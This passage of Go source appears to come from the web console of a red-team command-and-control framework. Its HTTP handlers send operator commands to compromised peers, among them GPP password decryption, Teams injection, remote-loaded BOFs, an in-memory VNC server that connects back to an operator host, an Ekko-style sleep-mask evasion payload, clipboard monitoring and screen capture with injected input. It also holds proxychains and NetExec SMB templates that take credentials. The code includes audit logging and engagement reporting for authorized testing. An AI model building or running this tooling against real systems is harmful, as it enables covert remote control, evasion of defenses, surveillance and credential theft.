				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
				return
			case "teams-inject":
				parts := strings.Fields(req.Command)
				out, err := runTeamsInject(parts[1:])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
				return
			case "gpp-decrypt":
				parts := strings.Fields(req.Command)
				out, err := runGPPDecrypt(parts[1:])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": webText(out), "type": "text"})
				return
			case "connect":
				parts := strings.Fields(req.Command)
				if len(parts) < 2 {
					// Enumerate connectable peers
					resp, err := client.Send("known-peers")
					if err != nil {
						json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
						return
					}
					json.NewEncoder(w).Encode(map[string]interface{}{"output": resp, "type": "connect-list"})
					return
				}
				// Check if arg is a number (index from previous enumeration)
				arg := parts[1]
				if idx, err := strconv.Atoi(arg); err == nil {
					// Resolve index: fetch known-peers and pick by index
					resp, err := client.Send("known-peers")
					if err != nil {
						json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
						return
					}
					var peers []struct {
						ID        string   `json:"id"`
						Addrs     []string `json:"addrs"`
						Connected bool     `json:"connected"`
					}
					if err := json.Unmarshal([]byte(resp), &peers); err != nil || idx < 1 || idx > len(peers) {
						json.NewEncoder(w).Encode(map[string]string{"error": fmt.Sprintf("Invalid index %d. Run 'connect' first.", idx)})
						return
					}
					p := peers[idx-1]
					if p.Connected {
						json.NewEncoder(w).Encode(map[string]string{"output": "Already connected to " + p.ID})
						return
					}
					if len(p.Addrs) == 0 {
						json.NewEncoder(w).Encode(map[string]string{"error": "No addresses known for this peer"})
						return
					}
					// Fetch local addresses to pick an address form this node can dial.
					localResp, localErr := client.Send("addrs")
					var localAddrs []string
					if localErr == nil {
						json.Unmarshal([]byte(localResp), &localAddrs)
					}
					dialAddr, ok := pickDialableAddr(p.Addrs, localAddrs)
					if !ok {
						json.NewEncoder(w).Encode(map[string]string{"error": "No address for this peer is dialable by this node (transport mismatch)"})
						return
					}
					cResp, cErr := client.Send("connect", dialAddr)
					if cErr != nil {
						json.NewEncoder(w).Encode(map[string]string{"error": cErr.Error()})
						return
					}
					json.NewEncoder(w).Encode(map[string]string{"output": cResp + " (" + p.ID[:20] + "...)"})
					return
				}
				// Full multiaddr
				resp, err := client.Send("connect", strings.Join(parts[1:], ""))
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]string{"output": resp})
				return
			case "addrs":
				resp, err := client.Send("addrs")
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]interface{}{"output": resp, "type": "json"})
				return
			case "sign":
				parts := strings.Fields(req.Command)
				if len(parts) < 2 {
					json.NewEncoder(w).Encode(map[string]string{"error": "usage: sign <key>"})
					return
				}
				resp, err := client.Send("sign", parts[1])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]string{"output": resp})
				return
			case "sign-file":
				parts := strings.Fields(req.Command)
				if len(parts) < 2 {
					json.NewEncoder(w).Encode(map[string]string{"error": "usage: sign-file <path>"})
					return
				}
				resp, err := client.Send("sign-file", parts[1])
				if err != nil {
					json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
					return
				}
				json.NewEncoder(w).Encode(map[string]string{"output": resp})
				return
			case "armory":
				parts := strings.Fields(req.Command)
				if len(parts) < 2 {
					json.NewEncoder(w).Encode(map[string]string{"output": "Usage: armory list|search|info|refresh|exec [args]"})
					return
				}
				sub := parts[1]
				switch sub {
				case "list":
					filterStr := ""
					if len(parts) > 2 {
						filterStr = strings.Join(parts[2:], " ")
					}
					var entries []armory.Entry
					if filterStr != "" {
						entries = armoryIndex.Search(filterStr)
					} else {
						entries = armoryIndex.List("", "")
					}
					jsonData, _ := json.Marshal(entries)
					json.NewEncoder(w).Encode(map[string]interface{}{"output": string(jsonData), "type": "armory-list"})
				case "search":
					if len(parts) < 3 {
						json.NewEncoder(w).Encode(map[string]string{"error": "usage: armory search <query>"})
						return
					}
					query := strings.Join(parts[2:], " ")
					entries := armoryIndex.Search(query)
					jsonData, _ := json.Marshal(entries)
					json.NewEncoder(w).Encode(map[string]interface{}{"output": string(jsonData), "type": "armory-list"})
				case "info":
					if len(parts) < 3 {
						json.NewEncoder(w).Encode(map[string]string{"error": "usage: armory info <name>"})
						return
					}
					name := parts[2]
					entries := armoryIndex.Search(name)
					var match *armory.Entry
					for i := range entries {
						if strings.EqualFold(entries[i].Name, name) {
							match = &entries[i]
							break
						}
					}
					if match == nil {
						json.NewEncoder(w).Encode(map[string]string{"error": "BOF not found: " + name})
						return
					}
					jsonData, _ := json.Marshal(match)
					json.NewEncoder(w).Encode(map[string]interface{}{"output": string(jsonData), "type": "armory-info"})
				case "refresh":
					armoryIndex.Refresh()
					count := len(armoryIndex.List("", ""))
					json.NewEncoder(w).Encode(map[string]string{"output": fmt.Sprintf("Armory refreshed: %d BOFs indexed", count)})
				case "install":
					if len(parts) < 3 {
						json.NewEncoder(w).Encode(map[string]string{"error": "usage: armory install <name>"})
						return
					}
					bofName := parts[2]
					entry, size, err := armoryIndex.Install(bofName)
					if err != nil {
						json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
						return
					}
					armoryIndex.Refresh()
					json.NewEncoder(w).Encode(map[string]string{"output": fmt.Sprintf("Installed %s (%d bytes, %s/%s)", entry.Name, size, entry.OS, entry.Arch)})
				case "sources":
					if armoryConfig == nil {
						json.NewEncoder(w).Encode(map[string]string{"output": "[]"})
						return
					}
					jsonData, _ := json.Marshal(armoryConfig.Sources)
					json.NewEncoder(w).Encode(map[string]interface{}{"output": string(jsonData), "type": "armory-sources"})
				case "add":
					if len(parts) < 4 {
						json.NewEncoder(w).Encode(map[string]string{"error": "usage: armory add <name> <url>"})
						return
					}
					aName, aURL := parts[2], parts[3]
					aFmt := ""
					if len(parts) > 4 {
						aFmt = parts[4]
					}
					if armoryConfig != nil {
						armoryConfig.Add(armory.ArmorySourceConfig{Name: aName, RepoURL: aURL, Enabled: true, Format: aFmt})
						armoryConfig.Save()
						homeDir, _ := os.UserHomeDir()
						if homeDir != "" {
							src, _ := armoryConfig.Get(aName)
							armoryIndex.AddProvider(armory.NewRemoteProvider(src, filepath.Join(homeDir, ".raccoons", "armory", "remote")))
						}
					}
					json.NewEncoder(w).Encode(map[string]string{"output": "Added armory: " + aName})
				case "remove":
					if len(parts) < 3 {
						json.NewEncoder(w).Encode(map[string]string{"error": "usage: armory remove <name>"})
						return
					}
					rName := parts[2]
					if armoryConfig != nil {
						armoryConfig.Remove(rName)
						armoryConfig.Save()
					}
					json.NewEncoder(w).Encode(map[string]string{"output": "Removed armory: " + rName})
				case "exec":
					if len(parts) < 3 {
						json.NewEncoder(w).Encode(map[string]string{"error": "usage: armory exec <name> [args] (requires peer selected)"})
						return
					}
					// armory exec is a peer command — needs an ID
					json.NewEncoder(w).Encode(map[string]string{"error": "armory exec requires a peer. Use 'use <peerID>' first."})
				default:
					json.NewEncoder(w).Encode(map[string]string{"error": "unknown armory subcommand: " + sub})
				}
				return
			case "proxy-env":
				port := "1080"
				if len(strings.Fields(req.Command)) > 1 {
					port = strings.Fields(req.Command)[1]
				}
				out := "# Shell:\n"
				out += "export ALL_PROXY=socks5h://127.0.0.1:" + port + "\n"
				out += "export HTTP_PROXY=socks5h://127.0.0.1:" + port + "\n"
				out += "export HTTPS_PROXY=socks5h://127.0.0.1:" + port + "\n"
				out += "export NO_PROXY=127.0.0.1,localhost\n\n"
				out += "# PowerShell:\n"
				out += "$env:ALL_PROXY=\"socks5h://127.0.0.1:" + port + "\"\n"
				out += "$env:HTTPS_PROXY=\"socks5h://127.0.0.1:" + port + "\""
				json.NewEncoder(w).Encode(map[string]string{"output": out})
				return
			case "proxy-config":
				port := "1080"
				if len(strings.Fields(req.Command)) > 1 {
					port = strings.Fields(req.Command)[1]
				}
				out := "# proxychains (~/.proxychains/proxychains.conf):\n"
				out += "[ProxyList]\n"
				out += "socks5  127.0.0.1  " + port + "\n\n"
				out += "# impacket-go:\n"
				out += "<tool> -proxy socks5h://127.0.0.1:" + port + "\n\n"
				out += "# NetExec via proxychains:\n"
				out += "proxychains -q nxc smb <target> -u <user> -p <pass>"
				json.NewEncoder(w).Encode(map[string]string{"output": out})
				return
			case "krb5-config":
				parts := strings.Fields(req.Command)
				if len(parts) < 3 {
					json.NewEncoder(w).Encode(map[string]string{"error": "usage: krb5-config <REALM> <KDC_IP> [port]"})
					return
				}
				realm := strings.ToUpper(parts[1])
				kdc := parts[2]
				port := "88"
				if len(parts) > 3 {
					port = parts[3]
				}
				out := "# /etc/krb5.conf\n"
				out += "[libdefaults]\n"
				out += "    default_realm = " + realm + "\n"
				out += "    dns_lookup_realm = false\n"
				out += "    dns_lookup_kdc = false\n\n"
				out += "[realms]\n"
				out += "    " + realm + " = {\n"
				out += "        kdc = " + kdc + ":" + port + "\n"
				out += "        admin_server = " + kdc + ":" + port + "\n"
				out += "    }\n\n"
				out += "[domain_realm]\n"
				out += "    ." + strings.ToLower(realm) + " = " + realm + "\n"
				out += "    " + strings.ToLower(realm) + " = " + realm
				json.NewEncoder(w).Encode(map[string]string{"output": out})
				return
			default:
				json.NewEncoder(w).Encode(map[string]string{"error": "global command not recognized or peer ID required"})
				return
			}
		}

		// vncbof: expand to an in-memory VNC-server BOF payload for req.ID's
		// platform, then dispatch as a normal peer command. Usage:
		//   vncbof <linux|linux-arm64|windows> <connect|bind> <host> <port>
		if pf := strings.Fields(req.Command); len(pf) >= 1 && pf[0] == "vncbof" {
			if len(pf) < 5 {
				json.NewEncoder(w).Encode(map[string]string{"error": "usage: vncbof <linux|linux-arm64|windows> <connect|bind> <host> <port>"})
				return
			}
			os, arch := vncbofOSArch(pf[1])
			port := 0
			fmt.Sscanf(pf[4], "%d", &port)
			payload, perr := vncbof.BuildPayload(os, arch, pf[2], pf[3], port)
			if perr != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": perr.Error()})
				return
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, req.ID, "vncbof "+pf[1]+" "+pf[2],
					fmt.Sprintf("host=%s port=%d", pf[3], port))
			}
			req.Command = payload
		}

		// sleepmask: expand to the ADV-1 Ekko-style sleep-mask BOF payload, then
		// dispatch as a normal peer command. Windows-x64 only. With no region args
		// it runs the self-verifying test mode; a region is masked RW+RC4+RX on a
		// timer-queue worker while the caller parks. Usage:
		//   sleepmask [regionBaseHex] [regionSize] [sleepMs]
		if pf := strings.Fields(req.Command); len(pf) >= 1 && pf[0] == "sleepmask" {
			base := ""
			size, sleepMs := 0, 1000
			if len(pf) >= 2 {
				base = pf[1]
			}
			if len(pf) >= 3 {
				fmt.Sscanf(pf[2], "%d", &size)
			}
			if len(pf) >= 4 {
				fmt.Sscanf(pf[3], "%d", &sleepMs)
			}
			payload, perr := sleepmaskbof.BuildPayload("windows", "x64", base, size, sleepMs)
			if perr != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": perr.Error()})
				return
			}
			mode := "self-test"
			if base != "" {
				mode = "region " + base
			}
			if auditLog != nil {
				auditLog.Log(audit.EventCommandSent, req.ID, "sleepmask "+mode,
					fmt.Sprintf("size=%d sleep_ms=%d", size, sleepMs))
			}
			req.Command = payload
		}

		// notes: controller-side peer annotation — never relayed to the agent.
		// Usage: notes (show), notes <text> (set), notes clear (clear)
		if pf := strings.Fields(req.Command); len(pf) >= 1 && pf[0] == "notes" {
			var out string
			switch {
			case len(pf) == 1:
				out = notesReport(req.ID)
			case len(pf) == 2 && (pf[1] == "clear" || pf[1] == "-"):
				out = setPeerNote(req.ID, "")
			default:
				out = setPeerNote(req.ID, strings.TrimSpace(strings.TrimPrefix(req.Command, "notes ")))
			}
			json.NewEncoder(w).Encode(map[string]string{"output": out})
			return
		}

		// persist: the catalogue-driven host-persistence lifecycle has its own
		// console-side dispatch (controller/persist_ops.go) — handled much
		// earlier in this handler, right after the isLocalOnlyCommand check
		// above, so it runs whether or not req.ID is set. See that block's own
		// comment for why it could not live down here (it also could not live
		// inside the `req.ID == ""` block above: ledger/verify-callback need
		// no peer and must still work when req.ID == "").

		// Peer commands
		cmdID, err := client.Send("send", req.ID, req.Command)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "send failed: " + err.Error()})
			return
		}
		if cmdID == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "not signed in or command rejected"})
			return
		}
		// Track in the command queue so the header widget shows it live and the
		// eventual (possibly late) result is never lost.
		commandQueue.register(cmdID, req.Command, req.ID, "web")
		// Audit every dispatched command (timestamped by the audit logger). The
		// REPL command cases log their own redacted line; the web path had no
		// audit trail until now. Redact the same credential token the queue does.
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, req.ID, redactCommandForQueue(req.Command), "web")
		}
		resp, err := client.WaitAsync(cmdID, timeout)
		if err != nil {
			if err.Error() == "timeout" {
				// Still running — leave the queue entry as running; the async
				// result will complete it via handleAsyncMessages.
				json.NewEncoder(w).Encode(map[string]string{"output": "[cmd:" + cmdID + "] Command sent. Output will appear asynchronously.", "cmdId": cmdID})
			} else {
				commandQueue.complete(cmdID, err.Error(), cmdError)
				json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			}
			return
		}
		commandQueue.complete(cmdID, resp, cmdDone)
		json.NewEncoder(w).Encode(map[string]string{"output": resp})
	})
	// /api/queue — the command queue/status for the header widget.
	//   GET /api/queue           → {items:[…without output…], running, done, error}
	//   GET /api/queue?id=<id>   → a single command WITH its full output
	mux.HandleFunc("/api/queue", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if id := r.URL.Query().Get("id"); id != "" {
			it, ok := commandQueue.get(id)
			if !ok {
				w.WriteHeader(404)
				json.NewEncoder(w).Encode(map[string]string{"error": "unknown command id"})
				return
			}
			json.NewEncoder(w).Encode(it)
			return
		}
		running, done, errored := commandQueue.counts()
		json.NewEncoder(w).Encode(map[string]interface{}{
			"items":   commandQueue.list(),
			"running": running,
			"done":    done,
			"error":   errored,
		})
	})
	// /api/audit — the operator event log for the header widget. Returns the
	// most recent events NEWEST FIRST from the in-memory ring (the current
	// controller session; the complete history is the audit JSONL file on disk).
	// Secrets are already redacted at each auditLog.Log call site, so entries
	// carry no plaintext credentials.
	mux.HandleFunc("/api/audit", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if auditLog == nil {
			json.NewEncoder(w).Encode(map[string]interface{}{"events": []interface{}{}, "total": 0, "enabled": false})
			return
		}
		limit := 200
		if v := r.URL.Query().Get("limit"); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n > 0 {
				limit = n
			}
		}
		json.NewEncoder(w).Encode(map[string]interface{}{
			"events":     auditLog.Recent(limit),
			"total":      auditLog.Total(), // lifetime count in the durable file (>= retained once history exceeds the ring)
			"retained":   auditLog.Len(),   // how many of those are held in the in-memory ring
			"enabled":    true,
			"engagement": getActiveEngagement(), // "" unless an engagement is active; gates report export
			// THE LOG SAYS WHETHER IT IS STILL BEING WRITTEN. The ring fills
			// from memory, so a broken file looks identical to a working one in
			// this response — and the Loot card promises every reveal is
			// recorded. If that stopped being true, it has to show here.
			"write_failed": auditWriteStatus(),
		})
	})
	// ATT&CK technique catalog — every technique the operator-log auto-tagger
	// can emit (ID → name/tactic), so the UI can render badge tooltips and a
	// TTP legend without hardcoding the table client-side.
	mux.HandleFunc("/api/attack/catalog", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("Cache-Control", "public, max-age=3600")
		json.NewEncoder(w).Encode(map[string]interface{}{
			"techniques": attack.Catalog(),
		})
	})
	// Engagement report export — generates the redacted engagement report
	// (timeline, findings, lateral graph, ATT&CK/TTP section) on demand and
	// serves it as a download. Only available when the controller was launched
	// with -engagement; otherwise there is no scoped audit log to report on.
	mux.HandleFunc("/api/engagement/report", func(w http.ResponseWriter, r *http.Request) {
		if activeEngagement == "" {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusNotFound)
			json.NewEncoder(w).Encode(map[string]interface{}{
				"error": "no active engagement — launch the controller with -engagement <name> to enable report export",
			})
			return
		}
		format := strings.ToLower(strings.TrimSpace(r.URL.Query().Get("format")))
		if format == "" {
			format = "markdown"
		}
		report, err := engagement.Generate(activeEngagement, format)
		if err != nil {
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusBadRequest)
			json.NewEncoder(w).Encode(map[string]interface{}{"error": err.Error()})
			return
		}
		ext, ctype := "md", "text/markdown; charset=utf-8"
		switch format {
		case "json":
			ext, ctype = "json", "application/json"
		case "html", "htm":
			ext, ctype = "html", "text/html; charset=utf-8"
		}
		// activeEngagement passed engagement.validName (only [-_.+a-zA-Z0-9], no
		// separators), so it is safe to embed in the download filename as-is.
		fname := "engagement_" + activeEngagement + "." + ext
		w.Header().Set("Content-Type", ctype)
		w.Header().Set("Content-Disposition", "attachment; filename=\""+fname+"\"")
		w.Write([]byte(report))
	})
	registerEngagementHandlers(mux)
	registerSMBHandlers(mux)
	// Operator journal (notepad) for the ACTIVE engagement. GET lists notes; POST
	// adds a Markdown note. Both require an active engagement (notes are stored in
	// its own notes/notebook.jsonl and flow into the report).
	mux.HandleFunc("/api/notes", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		name := getActiveEngagement()
		if name == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "no active engagement — select one in Settings ▸ Engagement first"})
			return
		}
		switch r.Method {
		case http.MethodGet:
			notes, err := engagement.ListNotes(name)
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				return
			}
			json.NewEncoder(w).Encode(map[string]interface{}{"engagement": name, "notes": notes})
		case http.MethodPost:
			var body struct {
				Text string   `json:"text"`
				Tags []string `json:"tags"`
			}
			if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
				return
			}
			n, err := engagement.AddNote(name, engagement.Note{Text: body.Text, Tags: body.Tags, Operator: operatorName})
			if err != nil {
				json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
				return
			}
			json.NewEncoder(w).Encode(map[string]interface{}{"ok": true, "note": n})
		default:
			json.NewEncoder(w).Encode(map[string]string{"error": "GET or POST required"})
		}
	})
	// POST {id, text, tags} — edit an existing text note in place (preserves its
	// timestamp/screenshot/caption, stamps an edit time).
	mux.HandleFunc("/api/notes/update", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "POST required"})
			return
		}
		name := getActiveEngagement()
		if name == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "no active engagement — select one in Settings ▸ Engagement first"})
			return
		}
		var body struct {
			ID   string   `json:"id"`
			Text string   `json:"text"`
			Tags []string `json:"tags"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&body); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		n, err := engagement.UpdateNote(name, body.ID, body.Text, body.Tags)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{"ok": true, "note": n})
	})
	// POST {filename, data(base64, optionally a data: URI), caption, text} — attach a
	// screenshot (validated + stored under notes/screenshots) to a new note.
	mux.HandleFunc("/api/notes/screenshot", func(w http.ResponseWriter, r *http.Request) {
		name := getActiveEngagement()
		// GET ?file=screenshots/<f> serves a stored screenshot (for the journal
		// thumbnails). Traversal is refused — the file must resolve inside notes/.
		if r.Method == http.MethodGet {
			if name == "" {
				http.Error(w, "no active engagement", http.StatusBadRequest)
				return
			}
			rel := r.URL.Query().Get("file")
			notesDir, err := engagement.NotesDir(name)
			if err != nil {
				http.Error(w, "bad request", http.StatusBadRequest)
				return
			}
			full := filepath.Join(notesDir, filepath.FromSlash(rel))
			if clean := filepath.Clean(full); !strings.HasPrefix(clean, filepath.Clean(notesDir)+string(os.PathSeparator)) {
				http.Error(w, "forbidden", http.StatusForbidden)
				return
			}
			http.ServeFile(w, r, full)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		if r.Method != http.MethodPost {
			json.NewEncoder(w).Encode(map[string]string{"error": "GET or POST required"})
			return
		}
		if name == "" {
			json.NewEncoder(w).Encode(map[string]string{"error": "no active engagement — select one in Settings ▸ Engagement first"})
			return
		}
		var body struct {
			Filename string   `json:"filename"`
			Data     string   `json:"data"`
			Caption  string   `json:"caption"`
			Text     string   `json:"text"`
			Tags     []string `json:"tags"`
		}
		// 16 MiB cap: base64 inflates ~33%, so this bounds an ~8 MiB image (the
		// engagement store's own screenshot cap).
		if err := json.NewDecoder(io.LimitReader(r.Body, 16<<20)).Decode(&body); err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "invalid JSON: " + err.Error()})
			return
		}
		raw := body.Data
		if i := strings.Index(raw, ","); strings.HasPrefix(raw, "data:") && i > 0 {
			raw = raw[i+1:] // strip the "data:image/png;base64," prefix
		}
		img, err := base64.StdEncoding.DecodeString(strings.TrimSpace(raw))
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": "bad base64 image data"})
			return
		}
		fname := body.Filename
		if strings.TrimSpace(fname) == "" {
			fname = "paste.png"
		}
		rel, err := engagement.SaveScreenshot(name, fname, img)
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		n, err := engagement.AddNote(name, engagement.Note{Text: body.Text, Tags: body.Tags, Screenshot: rel, Caption: body.Caption, Operator: operatorName})
		if err != nil {
			json.NewEncoder(w).Encode(map[string]string{"error": err.Error()})
			return
		}
		json.NewEncoder(w).Encode(map[string]interface{}{"ok": true, "note": n})
	})
	mux.HandleFunc("/static/racc_logo.png", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/png")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.RaccLogo)
	})
	// The report editor's CRDT, as its own script.
	//
	// NOT inlined into the page like everything else, because this is the only
	// browser code with a Go counterpart whose behaviour it must match exactly
	// (pkg/rga). Keeping it a file means static/rga_conformance_test.go can
	// load the SAME bytes the browser gets and run them against the Go
	// implementation, rather than against a copy that could drift.
	mux.HandleFunc("/static/rga.js", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/javascript; charset=utf-8")
		// No caching: the operator console is served from a binary that is
		// rebuilt often, and a stale CRDT in a browser tab would diverge from
		// the server's — the one bug this file exists to avoid.
		w.Header().Set("Cache-Control", "no-store")
		w.Write(static.RGAJS)
	})
	// Rascal mark — used as the operator console's favicon.
	mux.HandleFunc("/static/rascal.png", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/png")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.Rascal)
	})
	// AD domain symbol — drawn here; the graph page inlines its own copy.
	mux.HandleFunc("/static/ad.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.ADIcon)
	})
	// The raccoon with a bandana — the evasion builder's Bandit mark.
	mux.HandleFunc("/static/raccoon-bandit.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.RaccoonBandit)
	})
	// Overlay peer symbol — drawn here; the graph page inlines its own copy.
	mux.HandleFunc("/static/ovl.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.OVLIcon)
	})
	// The project raccoon as a vector — the small marks use this, not the
	// 281 kB PNG.
	mux.HandleFunc("/static/raccoon.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.RaccoonVector)
	})
	// The evasion builder's Shellcode and Evasion Pipeline tab marks.
	mux.HandleFunc("/static/shell.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.ShellIcon)
	})
	mux.HandleFunc("/static/pipe.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.PipeIcon)
	})
	// The Evasion Pipeline's two language marks. MASCOTS AND NOT LOGOS: the Rust
	// logo's policy forbids combining it with other elements and the Go wordmark
	// is Google's, so both are drawn in-tree. The gopher's original is CC-BY, so
	// THIRD-PARTY-NOTICES.md attribution is a condition of the licence rather
	// than a courtesy — static/langselector_test.go fails without it.
	mux.HandleFunc("/static/gopher.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.GopherIcon)
	})
	mux.HandleFunc("/static/ferris.svg", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "image/svg+xml")
		w.Header().Set("Cache-Control", "public, max-age=86400")
		w.Write(static.FerrisIcon)
	})
	mux.HandleFunc("/api/peers", func(w http.ResponseWriter, r *http.Request) {
		resp, err := client.Send("peerlist")
		if err != nil {
			http.Error(w, `{"error":"`+err.Error()+`"}`, 500)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		w.Write([]byte(resp))
	})

	rdpExecFn := func(peerID, command string, timeout time.Duration) (string, error) {
		cmdID, err := client.Send("send", peerID, command)
		if err != nil {
			return "", err
		}
		if cmdID == "" {
			return "", fmt.Errorf("not signed in or command rejected")
		}
		return client.WaitAsync(cmdID, timeout)
	}
	rdpStreamFn := func(peerID string) (<-chan []byte, func(), error) {
		sessionID, err := client.Send("screen", peerID)
		if err != nil {
			return nil, nil, err
		}
		b64Ch, ipcCleanup := client.SubscribeStream(sessionID)
		bytesCh := make(chan []byte, 32)
		go func() {
			defer close(bytesCh)
			for b64 := range b64Ch {
				data, err := base64.StdEncoding.DecodeString(b64)
				if err != nil {
					continue
				}
				select {
				case bytesCh <- data:
				default:
				}
			}
		}()
		cleanup := func() {
			ipcCleanup()
			client.Send("screen-stop", peerID)
		}
		return bytesCh, cleanup, nil
	}
	// THE SCREENSHOT VIEWER IS /ws/screen, because that is what it is: it streams
	// screenshots and sends synthetic input, and pkg/rdpview's own package
	// comment says it speaks no RDP.
	//
	// It used to be registered as "/ws/rdp" and kept that name after the card was
	// renamed to "Screen". Adding the real RDP client made the collision
	// audible — ServeMux.HandleFunc panics on a duplicate pattern, so the
	// controller crashed on start rather than quietly serving the wrong thing on
	// the honest-looking route.
	mux.HandleFunc("/ws/screen", rdpview.Handler(rdpExecFn, rdpStreamFn))

	// Clipboard monitor feed (T1115): start (or restart) a clipboard monitor on
	// the selected peer and bridge each streamed change up to the browser as SSE.
	// Closing the EventSource (navigating away / clicking stop) cancels the request
	// context → the deferred "clipboard stop" tears the on-target monitor down.
	mux.HandleFunc("/api/clipboard/monitor", func(w http.ResponseWriter, r *http.Request) {
		peer := strings.TrimSpace(r.URL.Query().Get("peer"))
		if peer == "" {
			http.Error(w, `{"error":"peer required"}`, http.StatusBadRequest)
			return
		}
		// Sanitize the interval to a bare integer — it is concatenated into the peer
		// command line, so never trust the raw query value.
		interval := 0
		if v := strings.TrimSpace(r.URL.Query().Get("interval")); v != "" {
			interval, _ = strconv.Atoi(v)
		}
		flusher, ok := w.(http.Flusher)
		if !ok {
			http.Error(w, `{"error":"streaming unsupported"}`, http.StatusInternalServerError)
			return
		}

		// Subscribe BEFORE issuing the command so no early change is missed.
		b64Ch, cleanup := client.SubscribeStream("clip-" + peer)
		defer cleanup()

		cmd := "clipboard monitor"
		if interval > 0 {
			cmd += " " + strconv.Itoa(interval)
		}
		if _, err := client.Send("send", peer, cmd); err != nil {
			http.Error(w, `{"error":"`+err.Error()+`"}`, http.StatusInternalServerError)
			return
		}
		defer client.Send("send", peer, "clipboard stop")
		if auditLog != nil {
			auditLog.Log(audit.EventCommandSent, peer, cmd, "")
		}

		w.Header().Set("Content-Type", "text/event-stream")
		w.Header().Set("Cache-Control", "no-cache")
		w.Header().Set("Connection", "keep-alive")
		flusher.Flush()

		for {
			select {
			case <-r.Context().Done():
				return
			case b64, ok := <-b64Ch:
				if !ok {
					return
				}
				entry, err := base64.StdEncoding.DecodeString(b64)
				if err != nil {
					continue
				}
				fmt.Fprintf(w, "data: %s\n\n", entry)
				flusher.Flush()
			}
		}
	})

	// Interactive VNC viewer: the controller reverse-listens, deploys the
	// in-memory VNC-server BOF to the peer (connect mode), and bridges the RFB
	// session to the browser. Analogous to /ws/rdp but the RFB socket carries
	// both frames and input.
	vncDispatchFn := func(peerID, osTok, mode, host string, port int) (string, error) {
		osName, arch := vncbofOSArch(osTok)
		payload, err := vncbof.BuildPayload(osName, arch, mode, host, port)
		if err != nil {
			return "", err
		}
		cmdID, err := client.Send("send", peerID, payload)
		if err != nil {
			return "", err
		}
		if cmdID == "" {
